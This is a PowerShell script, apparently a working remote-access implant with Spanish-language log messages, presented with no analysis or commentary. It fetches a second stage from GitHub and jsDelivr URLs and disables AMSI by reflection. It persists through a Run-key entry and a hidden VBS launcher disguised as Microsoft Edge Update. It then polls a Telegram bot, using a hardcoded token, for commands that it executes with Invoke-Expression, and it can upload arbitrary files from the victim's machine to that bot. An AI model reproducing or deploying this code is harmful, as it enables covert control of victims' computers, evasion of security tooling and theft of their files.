$TOK  = '9181149742:AAH1St2BXhpRxURps_cwvKVWnoSz-_-g_Gc'
$CHAT = '8850750237'
$dir  = "$env:LOCALAPPDATA\Microsoft\EdgeUpdate"
$self = "$dir\b.txt"
$vbs  = "$dir\upd.vbs"
$off  = "$dir\.o"
$LOG  = "$env:TEMP\beacon.log"
$SRC  = @('https://raw.githubusercontent.com/leorik13-booba/static/main/checkon.ps1',
          'https://cdn.jsdelivr.net/gh/leorik13-booba/static@main/checkon.ps1')

$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'

function L($m) { "$(Get-Date -f HH:mm:ss) $m" | Add-Content $LOG; Write-Host $m }
L "arranque pid=$PID existe_self=$(Test-Path $self)"

$B = "`$a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils');`$a.GetField('amsiInitFailed','NonPublic,Static').SetValue(`$null,`$true);"

if (-not (Test-Path $self)) {
    $c = $null
    foreach ($s in $SRC) {
        try { $x = (New-Object Net.WebClient).DownloadString($s) } catch { L "err $s"; continue }
        if ($x -and $x.Length -gt 200 -and $x -match 'EdgeUpd9') { $c = $x; break }
        L "descartado $s"
    }
    if (-not $c) { L 'sin contenido, aborto'; return }
    try {
        New-Item -ItemType Directory -Force $dir | Out-Null
        $c | Set-Content $self -Encoding UTF8
       $tpl = 'On Error Resume Next' + "`r`n" + 'CreateObject("WScript.Shell").Run "powershell -NoP -W Hidden -Ep Bypass -c ""{0}iex (gc ''{1}'' -Raw)""",0'
        Set-Content $vbs ($tpl -f $B, $self)
        New-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'EdgeUpdate' `
            -Value "wscript.exe //nologo //B `"$vbs`"" -PropertyType String -Force | Out-Null
        $arg = "-nop -W Hidden -Ep Bypass -c `"$B iex (gc '$self' -Raw)`""
        Start-Process powershell -ArgumentList $arg
        L 'instalado'
    } catch { L "ERROR install :: $_" }
    return
}

$mtx = New-Object Threading.Mutex($false, 'EdgeUpd9')
if (-not $mtx.WaitOne(0)) { L 'mutex ocupado'; exit }
L 'loop arriba'

function Reply([string]$t) {
    if (-not $t) { $t = 'ok' }
    if ($t.Length -gt 3500) { $t = $t.Substring(0, 3500) + "`n[...]" }
    Invoke-RestMethod "https://api.telegram.org/bot$TOK/sendMessage" -Method Post `
        -Body @{ chat_id = $CHAT; text = $t } -TimeoutSec 15 | Out-Null
}

while ($true) {
    $o = if (Test-Path $off) { [int](Get-Content $off) } else { 0 }
    try { $r = Invoke-RestMethod "https://api.telegram.org/bot$TOK/getUpdates?offset=$($o+1)&timeout=30" -TimeoutSec 45 }
    catch { Start-Sleep 15; continue }

    foreach ($u in $r.result) {
        $o = $u.update_id; $o | Set-Content $off
        if ($u.message.chat.id -ne $CHAT) { continue }
        $c = $u.message.text

        if ($c -eq 'die') {
            Reply 'chau'
            Remove-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'EdgeUpdate' -EA 0
            Remove-Item $vbs, $self, $off -Force -EA 0
            exit
        }
        if ($c -match '^sleep (\d+)') { Start-Sleep ([int]$matches[1]); Reply "dormi $($matches[1])s"; continue }
        if ($c -match '^up (.+)$') {
            curl.exe -s -F chat_id=$CHAT -F document=@"$($matches[1])" "https://api.telegram.org/bot$TOK/sendDocument" | Out-Null
            Reply 'enviado'
            continue
        }

        try { Reply ((Invoke-Expression $c 2>&1 | Out-String)) } catch { Reply "ERR: $_" }
    }
}
